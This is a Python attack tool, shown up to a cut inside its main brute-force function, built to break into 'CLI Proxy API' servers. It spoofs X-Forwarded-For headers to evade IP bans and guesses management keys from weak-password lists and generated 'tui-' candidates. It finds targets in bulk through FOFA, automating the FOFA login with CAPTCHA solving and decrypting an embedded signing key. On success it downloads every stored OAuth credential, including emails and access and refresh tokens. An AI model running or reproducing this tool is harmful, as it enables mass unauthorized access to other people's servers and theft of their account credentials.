#!/usr/bin/env python3
"""
CPA Management Key High-Concurrency Brute-Force
================================================
Exploits X-Forwarded-For IP ban bypass to brute-force management key
with multi-threaded concurrent requests. On success, auto-downloads
all OAuth credentials to ./cpa_oauth/

Usage:
    python3 brute_force.py <target:port>
    python3 brute_force.py 127.0.0.1:8317
    python3 brute_force.py --fofa
    python3 brute_force.py --fofa --fofa-query 'port:8317' -t 200
"""

import base64
import hashlib
import http.client
import http.cookiejar
import json
import re
import ssl
import subprocess
import tempfile
import time
import argparse
import sys
import os
import threading
from concurrent.futures import ThreadPoolExecutor
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
from Crypto.PublicKey import RSA
from Crypto.Signature import pkcs1_15
from Crypto.Hash import SHA256
from itertools import count
from urllib.parse import urlencode, quote, unquote, urlparse, parse_qs


FOFA_DEFAULT_QUERY = 'body="CLI Proxy API Server" || title="CLI Proxy API Management Center" || header="X-CPA-VERSION"'
FOFA_ENCRYPTED_API_KEY = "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"
FOFA_AES_KEY = "fofa-v5-secure-2025"
FOFA_APP_ID = "9e9fb94330d97833acfbc041ee1a76793f1bc691"
FOFA_PRIVATE_KEY = None


def _fofa_decrypt_api_key():
    """Decrypt FOFA API key (CryptoJS AES-256) to get RSA private key PEM."""
    global FOFA_PRIVATE_KEY
    if FOFA_PRIVATE_KEY:
        return FOFA_PRIVATE_KEY
    try:
        encrypted = base64.b64decode(FOFA_ENCRYPTED_API_KEY)
        salt = encrypted[8:16]
        ciphertext = encrypted[16:]
        # CryptoJS EVP_BytesToKey for AES-256
        d1 = hashlib.md5(FOFA_AES_KEY.encode() + salt).digest()
        d2 = hashlib.md5(d1 + FOFA_AES_KEY.encode() + salt).digest()
        d3 = hashlib.md5(d2 + FOFA_AES_KEY.encode() + salt).digest()
        key = d1 + d2  # 32 bytes
        iv = d3         # 16 bytes
        cipher = AES.new(key, AES.MODE_CBC, iv)
        FOFA_PRIVATE_KEY = unpad(cipher.decrypt(ciphertext), AES.block_size).decode('utf-8')
        return FOFA_PRIVATE_KEY
    except Exception as e:
        print(f"[-] Failed to decrypt FOFA API key: {e}")
        return None


def _fofa_sign(params, private_key_pem):
    """Generate FOFA API sign using RSA-SHA256."""
    # 过滤空值，排序，拼接
    filtered = {k: v for k, v in params.items() if str(v)}
    sorted_keys = sorted(filtered.keys())
    sign_str = ''.join(f"{k}{filtered[k]}" for k in sorted_keys)

    key = RSA.import_key(private_key_pem)
    h = SHA256.new(sign_str.encode('utf-8'))
    signature = pkcs1_15.new(key).sign(h)
    return base64.b64encode(signature).decode()


def fofa_search(query, cookies=None, api_key=None, max_pages=1):
    """Search FOFA for targets. Returns list of (ip, port) tuples."""
    if api_key:
        return fofa_search_api(query, api_key, max_pages)
    elif cookies:
        return fofa_search_web(query, cookies, max_pages)
    else:
        print("[-] FOFA requires API key or browser cookies.")
        print("[!] Options:")
        print("    1. Use --fofa-key with your FOFA API key")
        print("    2. Use --fofa-cookies with browser cookies")
        print("    3. Use --target-file with manually exported targets")
        return []

FOFA_LOGIN_URL = "/login"
FOFA_LOGIN_HOST = "i.nosec.org"
FOFA_LOGIN_SERVICE = "https://fofa.info/f_login"
FOFA_CAPTCHA_MAX_RETRIES = 10


def _parse_hidden_fields(html):
    """Extract hidden form fields from CSRF-protected login page."""
    fields = {}
    for match in re.finditer(
        r'<input[^>]*type=["\']hidden["\'][^>]*>', html, re.IGNORECASE
    ):
        tag = match.group(0)
        name_m = re.search(r'name=["\']([^"\']+)["\']', tag)
        value_m = re.search(r'value=["\']([^"\']*)["\']', tag)
        if name_m:
            fields[name_m.group(1)] = value_m.group(1) if value_m else ""
    return fields


def _try_import_ddddocr():
    try:
        import ddddocr
        return ddddocr.DdddOcr(show_ad=False)
    except Exception:
        return None


def fofa_auto_login(email, password, save_cookies=None):
    """
    Login to FOFA via i.nosec.org and return cookie string for fofa_search_web().

    Handles CSRF token extraction, CAPTCHA recognition (ddddocr with manual
    fallback), multi-hop redirect following, and cookie aggregation.

    Returns: cookie string or None on failure.
    """
    ctx = ssl.create_default_context()
    ocr = _try_import_ddddocr()
    if ocr:
        print("[*] ddddocr loaded for automatic CAPTCHA recognition")
    else:
        print("[*] ddddocr not available, will prompt for manual CAPTCHA input")

    for attempt in range(1, FOFA_CAPTCHA_MAX_RETRIES + 1):
        print(f"\n[*] Login attempt {attempt}/{FOFA_CAPTCHA_MAX_RETRIES}...")

        conn = http.client.HTTPSConnection(FOFA_LOGIN_HOST, timeout=30, context=ctx)
        login_path = f"{FOFA_LOGIN_URL}?locale=zh-CN&service={quote(FOFA_LOGIN_SERVICE, safe='')}"
        conn.request("GET", login_path, headers={
            "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            "Accept": "text/html,application/xhtml+xml",
        })
        resp = conn.getresponse()
        html = resp.read().decode("utf-8", errors="ignore")

        cookie_jar = http.cookiejar.CookieJar()
        for hdr in resp.getheaders():
            if hdr[0].lower() == "set-cookie":
                parts = hdr[1].split(";")[0].strip()
                if "=" in parts:
                    name, value = parts.split("=", 1)
                    cookie_jar.set_cookie(http.cookiejar.Cookie(
                        version=0, name=name.strip(), value=value.strip(),
                        port=None, port_specified=False,
                        domain=FOFA_LOGIN_HOST, domain_specified=True, domain_initial_dot=False,
                        path="/", path_specified=True,
                        secure=True, expires=None, discard=True,
                        comment=None, comment_url=None, rest={}, rfc2109=False,
                    ))

        hidden = _parse_hidden_fields(html)
        auth_token = hidden.get("authenticity_token", "")
        lt = hidden.get("lt", "")

        if not auth_token:
            print("[-] Failed to extract authenticity_token")
            conn.close()
            continue

        print(f"[+] Got CSRF tokens (auth_token={auth_token[:16]}...)")

        conn2 = http.client.HTTPSConnection(FOFA_LOGIN_HOST, timeout=30, context=ctx)
        cookie_str = "; ".join(f"{c.name}={c.value}" for c in cookie_jar)
        conn2.request("GET", "/rucaptcha/", headers={
            "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            "Accept": "image/*",
            "Referer": f"https://{FOFA_LOGIN_HOST}{login_path}",
            "Cookie": cookie_str,
        })
        captcha_resp = conn2.getresponse()
        captcha_data = captcha_resp.read()

        for hdr in captcha_resp.getheaders():
            if hdr[0].lower() == "set-cookie":
                parts = hdr[1].split(";")[0].strip()
                if "=" in parts:
                    name, value = parts.split("=", 1)
                    cookie_jar.set_cookie(http.cookiejar.Cookie(
                        version=0, name=name.strip(), value=value.strip(),
                        port=None, port_specified=False,
                        domain=FOFA_LOGIN_HOST, domain_specified=True, domain_initial_dot=False,
                        path="/", path_specified=True,
                        secure=True, expires=None, discard=True,
                        comment=None, comment_url=None, rest={}, rfc2109=False,
                    ))
        conn2.close()

        if len(captcha_data) < 100:
            print("[-] CAPTCHA download failed")
            conn.close()
            continue

        captcha_code = None
        if ocr:
            captcha_code = ocr.classification(captcha_data)
            print(f"[*] ddddocr recognized: {captcha_code}")

        if not captcha_code:
            captcha_file = os.path.join(tempfile.gettempdir(), "fofa_captcha.gif")
            with open(captcha_file, "wb") as f:
                f.write(captcha_data)
            print(f"[+] CAPTCHA saved to: {captcha_file}")
            try:
                subprocess.Popen(["open", captcha_file], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except FileNotFoundError:
                try:
                    subprocess.Popen(["xdg-open", captcha_file], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                except FileNotFoundError:
                    pass
            captcha_code = input("[?] Enter CAPTCHA code: ").strip()
            if not captcha_code:
                print("[-] No CAPTCHA code entered")
                conn.close()
                continue

        cookie_str = "; ".join(f"{c.name}={c.value}" for c in cookie_jar)
        form_data = urlencode({
            "utf8": "✓",
            "authenticity_token": auth_token,
            "lt": lt,
            "service": FOFA_LOGIN_SERVICE,
            "locale": "zh-CN",
            "username": email,
            "password": password,
            "_rucaptcha": captcha_code,
            "rememberMe": "on",
            "fofa_service": "on",
        })

        conn3 = http.client.HTTPSConnection(FOFA_LOGIN_HOST, timeout=30, context=ctx)
        conn3.request("POST", FOFA_LOGIN_URL, body=form_data, headers={
            "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept": "text/html,application/xhtml+xml",
            "Referer": f"https://{FOFA_LOGIN_HOST}{login_path}",
            "Origin": f"https://{FOFA_LOGIN_HOST}",
            "Cookie": cookie_str,
        })
        login_resp = conn3.getresponse()
        login_body = login_resp.read().decode("utf-8", errors="ignore")
        status = login_resp.status

        all_cookies = {}
        for c in cookie_jar:
            all_cookies[c.name] = c.value
        for hdr in login_resp.getheaders():
            if hdr[0].lower() == "set-cookie":
                parts = hdr[1].split(";")[0].strip()
                if "=" in parts:
                    name, value = parts.split("=", 1)
                    all_cookies[name.strip()] = value.strip()

        redirect_url = None
        for hdr in login_resp.getheaders():
            if hdr[0].lower() == "location":
                redirect_url = hdr[1]
                break
        conn3.close()

        if "验证码" in login_body:
            print(f"[-] CAPTCHA incorrect, retrying...")
            continue

        if "密码" in login_body and "错误" in login_body:
            print(f"[-] Invalid email or password")
            return None

        if status in (301, 302) and redirect_url:
            print(f"[*] Following redirect...")
            for _ in range(3):
                if not redirect_url:
                    break
                parsed = urlparse(redirect_url)
                if not parsed.hostname:
                    break
                ctx_r = ssl.create_default_context()
                if parsed.scheme == "https":
                    conn_r = http.client.HTTPSConnection(parsed.hostname, timeout=30, context=ctx_r)
                else:
                    conn_r = http.client.HTTPConnection(parsed.hostname, timeout=30)
                rpath = parsed.path
                if parsed.query:
                    rpath += "?" + parsed.query
                conn_r.request("GET", rpath, headers={
                    "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
                    "Cookie": "; ".join(f"{k}={v}" for k, v in all_cookies.items()),
                })
                r_resp = conn_r.getresponse()
                r_resp.read()
                for hdr in r_resp.getheaders():
                    if hdr[0].lower() == "set-cookie":
                        parts = hdr[1].split(";")[0].strip()
                        if "=" in parts:
                            name, value = parts.split("=", 1)
                            all_cookies[name.strip()] = value.strip()
                redirect_url = None
                for hdr in r_resp.getheaders():
                    if hdr[0].lower() == "location":
                        redirect_url = hdr[1]
                        break
                conn_r.close()

        fofa_token = all_cookies.get("fofa_token", "")
        fofa_refresh = all_cookies.get("fofa_refresh_token", "")

        if not fofa_token:
            print(f"[-] Login failed (HTTP {status})")
            if ocr and attempt < FOFA_CAPTCHA_MAX_RETRIES:
                print(f"[*] Retrying with new CAPTCHA...")
                continue
            return None

        result_cookies = f"fofa_token={fofa_token}"
        if fofa_refresh:
            result_cookies += f"; fofa_refresh_token={fofa_refresh}"
        for key in ("user", "__fcd"):
            if key in all_cookies:
                result_cookies += f"; {key}={all_cookies[key]}"

        print(f"[+] Login successful! Got fofa_token ({len(fofa_token)} chars)")

        if save_cookies:
            with open(save_cookies, "w") as f:
                f.write(result_cookies)
            print(f"[+] Cookies saved to: {save_cookies}")

        return result_cookies

    print(f"[-] All {FOFA_CAPTCHA_MAX_RETRIES} login attempts failed")
    return None


def fofa_load_cookies(cookie_file):
    """Load saved cookies from file."""
    try:
        with open(cookie_file) as f:
            return f.read().strip()
    except Exception as e:
        print(f"[-] Failed to load cookies from {cookie_file}: {e}")
        return None


DEFAULT_API_KEYS = ["your-api-key-1", "your-api-key-2", "your-api-key-3"]


class BruteForceState:
    def __init__(self):
        self.found = threading.Event()
        self.found_password = None
        self._lock = threading.Lock()

        self._ip_seq = count(1)
        self._attempts = 0
        self._attempts_lock = threading.Lock()
        self._print_lock = threading.Lock()

        self.start_time = 0

    def next_ip(self):
        n = next(self._ip_seq) % 16777214 + 1
        return f"10.{(n >> 16) & 0xFF}.{(n >> 8) & 0xFF}.{n & 0xFF or 1}"

    def increment_attempts(self):
        with self._attempts_lock:
            self._attempts += 1
            return self._attempts

    @property
    def attempts(self):
        with self._attempts_lock:
            return self._attempts

    def mark_found(self, password):
        with self._lock:
            if not self.found.is_set():
                self.found_password = password
                self.found.set()
                return True
        return False

    def log_progress(self, msg):
        with self._print_lock:
            print(msg, flush=True)


_thread_local = threading.local()


def get_connection(target_host, target_port):
    conn = getattr(_thread_local, "conn", None)
    if conn is None:
        conn = http.client.HTTPConnection(target_host, target_port, timeout=5)
        _thread_local.conn = conn
    return conn


def try_password(state, target_host, target_port, password, endpoint="/v0/management/config"):
    if state.found.is_set():
        return None, 0, None

    spoofed_ip = state.next_ip()
    headers = {
        "X-Forwarded-For": spoofed_ip,
        "Authorization": f"Bearer {password}",
    }

    try:
        conn = get_connection(target_host, target_port)
        conn.request("GET", endpoint, headers=headers)
        resp = conn.getresponse()
        body_bytes = resp.read()

        if resp.status == 200:
            body = json.loads(body_bytes) if body_bytes else {}
            return True, 200, body
        else:
            try:
                body = json.loads(body_bytes)
            except Exception:
                body = {"error": body_bytes.decode(errors="replace")}
            return False, resp.status, body

    except (http.client.RemoteDisconnected, ConnectionError, OSError):
        # Connection died — recreate next time
        _thread_local.conn = None
        return False, 0, {}
    except Exception:
        return False, 0, {}


def try_default_api_keys(state, target_host, target_port):
    """Try default API keys on /v1/models endpoint."""
    for key in DEFAULT_API_KEYS:
        success, code, _ = try_password(state, target_host, target_port, key, "/v1/models")
        if success and code == 200:
            return True, key

    return False, None


def worker(state, target_host, target_port, password):
    if state.found.is_set():
        return

    # 测试 /v1/models
    success, code, body = try_password(state, target_host, target_port, password, "/v1/models")
    if success and code == 200:
        elapsed = time.time() - state.start_time
        att = state.increment_attempts()
        if state.mark_found(password):
            state.log_progress(
                f"\n{'=' * 60}\n"
                f"  [+] PASSWORD FOUND (via /v1/models): '{password}'\n"
                f"  [+] Attempts: {att} | Time: {elapsed:.2f}s\n"
                f"  [+] Rate: {att / elapsed:.0f} attempts/sec\n"
                f"{'=' * 60}\n"
            )
        return

    # 测试 /v0/management/config
    success, code, body = try_password(state, target_host, target_port, password, "/v0/management/config")
    if success and code == 200:
        elapsed = time.time() - state.start_time
        att = state.increment_attempts()
        if state.mark_found(password):
            state.log_progress(
                f"\n{'=' * 60}\n"
                f"  [+] PASSWORD FOUND (via /v0/management/config): '{password}'\n"
                f"  [+] Attempts: {att} | Time: {elapsed:.2f}s\n"
                f"  [+] Rate: {att / elapsed:.0f} attempts/sec\n"
                f"{'=' * 60}\n"
            )
        return

    att = state.increment_attempts()

    if att % 500 == 0:
        elapsed = time.time() - state.start_time
        rate = att / elapsed if elapsed > 0 else 0
        state.log_progress(f"  [*] {att} attempts | {rate:.0f}/s | elapsed {elapsed:.0f}s")


def fofa_search_web(query, cookies, max_pages=1):
    """Search FOFA via API with browser cookies + RSA signing. Returns list of (ip, port) tuples."""
    qbase64 = base64.b64encode(query.encode()).decode()
    targets = []

    # 从 cookies 中提取 fofa_token
    fofa_token = None
    for cookie in cookies.split(';'):
        cookie = cookie.strip()
        if cookie.startswith('fofa_token='):
            fofa_token = cookie[11:]
            break

    if not fofa_token:
        print("[-] fofa_token not found in cookies")
        return []

    # 解密 API key 获取 RSA 私钥
    private_key_pem = _fofa_decrypt_api_key()
    if not private_key_pem:
        return []

    for page_num in range(1, max_pages + 1):
        ts = int(time.time() * 1000)

        # 构造签名参数
        sign_params = {
            'qbase64': qbase64,
            'filter_type': 'last_year',
            'page': page_num,
            'size': 10,
            'ts': ts,
            'lang': 'zh-CN',
        }
        sign = _fofa_sign(sign_params, private_key_pem)

        # 手动构造 URL 参数（filter_start_time 和 filter_end_time 不带 = 号）
        params = f"qbase64={quote(qbase64, safe='')}&filter_type=last_year&filter_start_time&filter_end_time&page={page_num}&size=10&ts={ts}&lang=zh-CN&sign={quote(sign, safe='')}&app_id={FOFA_APP_ID}"

        print(f"[*] FOFA API page {page_num}")

        try:
            ctx = ssl.create_default_context()
            conn = http.client.HTTPSConnection("api.fofa.info", timeout=30, context=ctx)

            path = f"/v1/search?{params}"
            headers = {
                "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "Accept": "*/*",
                "Accept-Language": "zh-CN,zh;q=0.9,en;q=0.8",
                "Authorization": fofa_token,
                "Referer": "https://fofa.info/",
                "Origin": "https://fofa.info",
                "X-Fofa-Timezone": "Asia/Shanghai",
            }

            conn.request("GET", path, headers=headers)
            resp = conn.getresponse()
            data = json.loads(resp.read().decode('utf-8', errors='ignore'))
            conn.close()

            if data.get('code') != 0:
                print(f"[-] FOFA API error: {data.get('message', 'unknown')}")
                break

            assets = data.get('data', {}).get('assets', [])
            if not assets:
                print(f"[-] No results on page {page_num}")
                break

            page_targets = []
            for asset in assets:
                ip = asset.get('ip', '')
                port = asset.get('port', 0)
                if ip and port:
                    page_targets.append((ip, int(port)))

            if not page_targets:
                print(f"[-] No valid targets on page {page_num}")
                break

            targets.extend(page_targets)
            print(f"[+] Page {page_num}: found {len(page_targets)} targets")

            time.sleep(2)

        except Exception as e:
            print(f"[-] Error on page {page_num}: {e}")
            break

    return targets


def fofa_search_api(query, api_key, max_pages=1):
    """Search FOFA via API. Returns list of (ip, port) tuples."""
    qbase64 = base64.b64encode(query.encode()).decode()
    targets = []

    for page_num in range(1, max_pages + 1):
        params = urlencode({
            "key": api_key,
            "qbase64": qbase64,
            "size": 100,
            "page": page_num,
            "fields": "ip,port",
        })
        url = f"https://fofa.info/api/v1/search/all?{params}"
        print(f"[*] FOFA API page {page_num}")

        try:
            ctx = ssl.create_default_context()
            conn = http.client.HTTPSConnection("fofa.info", timeout=30, context=ctx)
            conn.request("GET", url, headers={"User-Agent": "Mozilla/5.0"})
            resp = conn.getresponse()
            data = json.loads(resp.read())
            conn.close()

            if data.get("error"):
                print(f"[-] FOFA API error: {data.get('errmsg', 'unknown')}")
                break

            results = data.get("results", [])
            if not results:
                print(f"[-] No results on page {page_num}")
                break

            page_targets = []
            for row in results:
                if len(row) >= 2:
                    ip = row[0]
                    port = row[1]
                    if ip.count('.') == 3 and 1 <= int(port) <= 65535:
                        page_targets.append((ip, int(port)))

            targets.extend(page_targets)
            print(f"[+] Page {page_num}: found {len(page_targets)} targets")

        except Exception as e:
            print(f"[-] Error on page {page_num}: {e}")
            break

    return targets


def load_wordlist(path):
    with open(path) as f:
        return [line.strip() for line in f if line.strip()]


def generate_tui_passwords():
    """Generate generic TUI candidates: tui-{PID}-{nanosecond}."""
    passwords = []
    now = time.time()

    # Common PID ranges on Linux systems
    pid_range = (
        list(range(1, 100))
        + list(range(900, 1200))
        + list(range(3000, 4500))
        + list(range(10000, 10100))
    )

    # Last 24 hours, 1-minute resolution
    offsets = range(-86400, 0, 60)

    for pid in pid_range:
        for off in offsets:
            ns = int((now + off) * 1e9)
            passwords.append(f"tui-{pid}-{ns}")

    return passwords


def build_passwords(args):
    passwords = [
        # 空密码和简单数字
        "", " ", "0", "1", "2", "3", "4", "5", "6", "7", "8", "9",
        "10", "11", "12", "13", "14", "15", "16", "17", "18", "19", "20",
        "100", "123", "321", "456", "654", "789", "987",
        "0000", "1111", "1234", "4321", "5678", "6789", "9999",
        "12345", "54321", "123456", "654321", "1234567", "7654321",
        "12345678", "87654321", "123456789", "987654321", "1234567890",

        # CPA / CLI Proxy 专用
        "cpa", "CPA", "Cpa", "cpa123", "cpa1234", "cpa12345", "cpa123456",
        "cpakey", "cpa-key", "cpa_key", "cpa_secret", "cpa-management",
        "cli", "CLI", "cli123", "cli1234", "cli12345",
        "cliproxy", "cli-proxy", "cli_proxy", "cliproxy123", "cli-proxy-123",
        "cliproxykey", "cli-proxy-key", "cli_proxy_key",
        "proxy", "proxy123", "proxy1234", "proxykey", "proxy-key", "proxy_key",
        "management", "management123", "management-key", "management_key",
        "management-key-123", "management_key_123",
        "mgmt", "mgmt123", "mgmt-key", "mgmt_key",
        "cli-proxy-api", "cli_proxy_api", "cliproxyapi",

        # API / Token 相关
        "api", "api123", "api-key", "api_key", "apikey", "api-key-123",
        "token", "token123", "token-key", "token_key",
        "auth", "auth123", "auth-key", "auth_key",
        "key", "key123", "key1234", "key12345",
        "secret", "secret123", "secret-key", "secret_key", "secret1234",
        "access", "access-key", "access_key", "access123",
        "bearer", "bearer123", "bearer-key",
        "jwt", "jwt123", "jwt-secret", "jwt_key",

        # 通用默认密码
        "password", "password1", "password12", "password123", "password1234",
        "admin", "admin123", "admin1234", "admin12345", "admin123456",
        "root", "root123", "root1234", "root12345", "toor",
        "test", "test123", "test1234", "test12345",
        "guest", "guest123", "guest1234",
        "user", "user123", "user1234", "user12345",
        "default", "default123", "default-key", "default_key",
        "changeme", "change-me", "change_me",
        "letmein", "letmein123", "let-me-in",
        "welcome", "welcome123", "welcome1",
        "master", "master123", "master-key", "master_key",
        "super", "super123", "superuser", "superadmin",
        "system", "system123", "sysadmin",
        "internal", "internal123", "internal-key",

        # 常见弱密码
        "qwerty", "qwert", "qwert123", "qwerty123", "qwerty1234",
        "asdf", "asdf123", "asdf1234", "asdfgh", "asdfghjk",
        "zxcv", "zxcv123", "zxcvbn", "zxcvbnm",
        "qazwsx", "1qaz2wsx", "1q2w3e4r", "1q2w3e", "q1w2e3",
        "abc123", "abc1234", "abcd1234", "abcdef",
        "a1234", "a12345", "a123456", "a1234567",
        "iloveyou", "love", "lovely", "password1!",
        "passw0rd", "p@ssword", "p@ssw0rd", "P@ssw0rd",
        "admin@123", "Admin@123", "root@123", "test@123",

        # 服务名称相关
        "local", "localhost", "local-key", "local_key",
        "server", "server123", "server-key", "server_key",
        "gateway", "gateway123", "gateway-key",
        "backend", "backend123", "backend-key",
        "service", "service123", "service-key", "service_key",
        "node", "node123", "node-key", "node_key",
        "instance", "instance123", "instance-key",
        "cluster", "cluster123", "cluster-key",
        "deploy", "deploy123", "deploy-key", "deploy_key",
        "docker", "docker123", "docker-key",
        "k8s", "kubernetes", "k8s-secret",

        # 年份和日期
        "2020", "2021", "2022", "2023", "2024", "2025", "2026", "2027",
        "20202020", "20212021", "20222022", "20232023", "20242024", "20252025",
        "0101", "1231", "01012024", "01012025",

        # your-api-key 系列（CPA 默认）
        "your-api-key", "your-api-key-1", "your-api-key-2", "your-api-key-3",
        "your_api_key", "your_api_key_1", "your_api_key_2", "your_api_key_3",
        "your-management-key", "your-management-key-1",
        "your-secret-key", "your-secret-key-1",

        # 单字符和双字符
        "a", "b", "c", "d", "e", "f", "g", "h", "i", "j",
        "k", "l", "m", "n", "o", "p", "q", "r", "s", "t",
        "u", "v", "w", "x", "y", "z",
        "A", "B", "C", "D", "E", "F", "G", "H", "I", "J",
        "aa", "bb", "cc", "dd", "ee", "ff", "gg", "hh", "ii", "jj",
        "11", "22", "33", "44", "55", "66", "77", "88", "99", "00",
        "aaa", "bbb", "ccc", "111", "222", "333",
        "aaaa", "bbbb", "1111", "2222",

        # 环境相关
        "dev", "dev123", "dev-key", "development",
        "staging", "staging123", "staging-key",
        "prod", "prod123", "prod-key", "production",
        "debug", "debug123", "debug-key",
        "demo", "demo123", "demo-key",
        "temp", "temp123", "temp-key", "temporary",
        "backup", "backup123", "backup-key",
        "monitor", "monitor123", "monitor-key",
        "health", "health123", "health-check",
        "status", "status123",
        "metrics", "metrics123",
    ]

    if args.wordlist and os.path.exists(args.wordlist):
        extra = load_wordlist(args.wordlist)
        passwords.extend(extra)
        print(f"[*] Loaded {len(extra)} passwords from {args.wordlist}")

    if args.tui:
        tui = generate_tui_passwords()
        passwords.extend(tui)
        print(f"[*] Generated {len(tui)} TUI candidates")

    seen = set()
    unique = []
    for p in passwords:
        if p not in seen:
            seen.add(p)
            unique.append(p)
    return unique


def download_credentials(state, target_host, target_port, management_key, output_dir="./cpa_oauth"):
    os.makedirs(output_dir, exist_ok=True)

    spoofed_ip = state.next_ip()
    headers = {
        "X-Forwarded-For": spoofed_ip,
        "Authorization": f"Bearer {management_key}",
    }

    try:
        conn = http.client.HTTPConnection(target_host, target_port, timeout=10)
        conn.request("GET", "/v0/management/auth-files", headers=headers)
        resp = conn.getresponse()
        data = json.loads(resp.read())
    except Exception as e:
        print(f"[-] Failed to list auth files: {e}")
        return []

    files = data.get("files", [])
    if not files:
        print("[-] No credential files found")
        return []

    print(f"[+] Found {len(files)} credential file(s), downloading to {output_dir}/\n")

    saved = []
    for i, f in enumerate(files):
        name = f.get("name", f.get("id", ""))
        if not name:
            continue

        spoofed_ip = state.next_ip()
        dl_headers = {
            "X-Forwarded-For": spoofed_ip,
            "Authorization": f"Bearer {management_key}",
        }

        try:
            dl_conn = http.client.HTTPConnection(target_host, target_port, timeout=10)
            dl_conn.request("GET", f"/v0/management/auth-files/download?name={name}", headers=dl_headers)
            resp = dl_conn.getresponse()
            cred = json.loads(resp.read())

            save_path = os.path.join(output_dir, name)
            with open(save_path, "w") as fp:
                json.dump(cred, fp, indent=2)

            print(f"  [{i + 1}] {name}")
            print(f"      Email:         {cred.get('email', 'N/A')}")
            print(f"      Type:          {cred.get('type', 'N/A')}")
            print(f"      Expires:       {cred.get('expired', 'N/A')}")
            print(f"      Refresh Token: {cred.get('refresh_token', 'N/A')}")
            at = cred.get("access_token", "")
            print(f"      Access Token:  {at[:70]}...")
            print(f"      Saved to:      {save_path}\n")

            saved.append(save_path)
        except Exception as e:
            print(f"  [-] Failed: {name} -> {e}")

    return saved


def run_bruteforce(args, target_host, target_port, passwords, summary_prefix=""):
    """Run brute-force against a single target. Returns (found, password, saved_files)."""
    state = BruteForceState()

    target_str = f"{target_host}:{target_port}"

    # Try default API keys on /v1/models first
